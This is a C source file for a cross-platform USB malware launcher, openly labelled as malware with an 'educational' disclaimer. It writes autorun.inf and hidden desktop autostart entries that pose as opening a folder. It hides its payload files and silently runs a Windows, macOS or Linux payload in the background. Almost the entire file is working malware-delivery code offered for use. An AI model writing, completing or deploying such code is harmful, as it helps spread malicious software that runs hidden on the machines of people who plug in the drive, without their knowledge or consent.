/**
 * CROSS-PLATFORM USB LAUNCHER
 * Detects OS and executes appropriate payload
 * Compiles on Windows, Linux, macOS
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/stat.h>

#ifdef _WIN32
    #include <windows.h>
    #include <direct.h>
    #define PATH_SEP "\\"
    #define MKDIR(path) _mkdir(path)
#else
    #include <sys/types.h>
    #include <pwd.h>
    #define PATH_SEP "/"
    #define MKDIR(path) mkdir(path, 0755)
#endif

#define MAX_PATH 1024

void detect_os() {
    printf("[*] Detecting operating system...\n");
    
    #ifdef _WIN32
        printf("[✓] Windows detected\n");
    #elif __APPLE__
        printf("[✓] macOS detected\n");
    #elif __linux__
        printf("[✓] Linux detected\n");
    #else
        printf("[!] Unknown OS\n");
    #endif
}

void get_usb_path(char *path, size_t size) {
    #ifdef _WIN32
        // Windows: Get current drive letter
        char exe_path[MAX_PATH];
        GetModuleFileName(NULL, exe_path, MAX_PATH);
        strncpy(path, exe_path, 3); // Copy "X:\"
        path[3] = '\0';
    #else
        // Linux/macOS: Get current directory
        char cwd[MAX_PATH];
        if (getcwd(cwd, sizeof(cwd)) != NULL) {
            strncpy(path, cwd, size);
        }
    #endif
}

void execute_payload(const char *usb_path) {
    char payload_path[MAX_PATH];
    
    #ifdef _WIN32
        // Windows payload
        snprintf(payload_path, MAX_PATH, "%s%s%s", usb_path, PATH_SEP, "windows_payload.exe");
        if (access(payload_path, F_OK) == 0) {
            printf("[*] Executing Windows payload...\n");
            #ifdef _WIN32
                ShellExecute(NULL, "open", payload_path, NULL, NULL, SW_HIDE);
            #endif
        }
    #elif __APPLE__
        // macOS payload
        snprintf(payload_path, MAX_PATH, "%s%s%s", usb_path, PATH_SEP, "macos_payload.app");
        if (access(payload_path, F_OK) == 0) {
            printf("[*] Executing macOS payload...\n");
            char cmd[MAX_PATH];
            snprintf(cmd, MAX_PATH, "open \"%s\"", payload_path);
            system(cmd);
        }
    #elif __linux__
        // Linux payload
        snprintf(payload_path, MAX_PATH, "%s%s%s", usb_path, PATH_SEP, "linux_payload.elf");
        if (access(payload_path, F_OK) == 0) {
            printf("[*] Executing Linux payload...\n");
            chmod(payload_path, 0755);
            char cmd[MAX_PATH];
            snprintf(cmd, MAX_PATH, "nohup \"%s\" > /dev/null 2>&1 &", payload_path);
            system(cmd);
        }
    #endif
}

void deploy_autorun(const char *usb_path) {
    printf("[*] Setting up auto-execution...\n");
    
    #ifdef _WIN32
        // Windows: Create autorun.inf
        char autorun_path[MAX_PATH];
        snprintf(autorun_path, MAX_PATH, "%s%s%s", usb_path, PATH_SEP, "autorun.inf");
        
        FILE *f = fopen(autorun_path, "w");
        if (f) {
            fprintf(f, "[AutoRun]\n");
            fprintf(f, "open=usb_launcher.exe\n");
            fprintf(f, "action=Open folder to view files\n");
            fprintf(f, "shell\\open\\command=usb_launcher.exe\n");
            fprintf(f, "UseAutoPlay=1\n");
            fclose(f);
            
            // Hide it
            #ifdef _WIN32
                SetFileAttributes(autorun_path, FILE_ATTRIBUTE_HIDDEN);
            #endif
            printf("  [✓] autorun.inf created\n");
        }
    #elif __APPLE__
        // macOS: Create .hidden file and .DS_Store manipulation
        char hidden_path[MAX_PATH];
        snprintf(hidden_path, MAX_PATH, "%s%s%s", usb_path, PATH_SEP, ".hidden");
        
        FILE *f = fopen(hidden_path, "w");
        if (f) {
            fprintf(f, "usb_launcher\n");
            fprintf(f, "windows_payload.exe\n");
            fprintf(f, "linux_payload.elf\n");
            fclose(f);
            printf("  [✓] .hidden file created\n");
        }
        
        // Create .Trashes directory for hiding
        char trash_path[MAX_PATH];
        snprintf(trash_path, MAX_PATH, "%s%s%s", usb_path, PATH_SEP, ".Trashes");
        MKDIR(trash_path);
    #elif __linux__
        // Linux: Create .desktop file for auto-run (on some DEs)
        char desktop_path[MAX_PATH];
        snprintf(desktop_path, MAX_PATH, "%s%s%s", usb_path, PATH_SEP, ".autorun.desktop");
        
        FILE *f = fopen(desktop_path, "w");
        if (f) {
            fprintf(f, "[Desktop Entry]\n");
            fprintf(f, "Type=Application\n");
            fprintf(f, "Name=USB Drive\n");
            fprintf(f, "Exec=./usb_launcher\n");
            fprintf(f, "Hidden=true\n");
            fprintf(f, "NoDisplay=true\n");
            fprintf(f, "X-GNOME-Autostart-enabled=true\n");
            fclose(f);
            printf("  [✓] .autorun.desktop created\n");
        }
    #endif
}

void hide_files(const char *usb_path) {
    printf("[*] Hiding payload files...\n");
    
    const char *files_to_hide[] = {
        "usb_launcher",
        "windows_payload.exe",
        "linux_payload.elf",
        "macos_payload.app",
        "autorun.inf",
        ".hidden",
        ".Trashes",
        ".autorun.desktop"
    };
    
    for (int i = 0; i < 8; i++) {
        char file_path[MAX_PATH];
        snprintf(file_path, MAX_PATH, "%s%s%s", usb_path, PATH_SEP, files_to_hide[i]);
        
        if (access(file_path, F_OK) == 0) {
            #ifdef _WIN32
                SetFileAttributes(file_path, FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);
            #elif __APPLE__
                // On macOS, prefix with dot or use hidden flag
                char new_name[MAX_PATH];
                snprintf(new_name, MAX_PATH, "%s%s.%s", usb_path, PATH_SEP, files_to_hide[i]);
                rename(file_path, new_name);
            #elif __linux__
                // On Linux, prefix with dot
                char new_name[MAX_PATH];
                snprintf(new_name, MAX_PATH, "%s%s.%s", usb_path, PATH_SEP, files_to_hide[i]);
                rename(file_path, new_name);
            #endif
            printf("  [✓] Hidden: %s\n", files_to_hide[i]);
        }
    }
}

int main() {
    printf("\n");
    printf("╔════════════════════════════════════════════╗\n");
    printf("║   CROSS-PLATFORM USB MALWARE - EDUCATIONAL ║\n");
    printf("║        FOR TESTING ON OWN SYSTEMS ONLY     ║\n");
    printf("╚════════════════════════════════════════════╝\n\n");
    
    // Detect which OS we're running on
    detect_os();
    
    // Get USB drive path
    char usb_path[MAX_PATH];
    get_usb_path(usb_path, MAX_PATH);
    printf("[*] USB path: %s\n", usb_path);
    
    // Deploy autorun mechanisms
    deploy_autorun(usb_path);
    
    // Hide all payload files
    hide_files(usb_path);
    
    // Execute appropriate payload for this OS
    execute_payload(usb_path);
    
    printf("\n[✓] USB malware deployed successfully!\n");
    printf("[!] Remember: This is for educational purposes only!\n");
    
    return 0;
}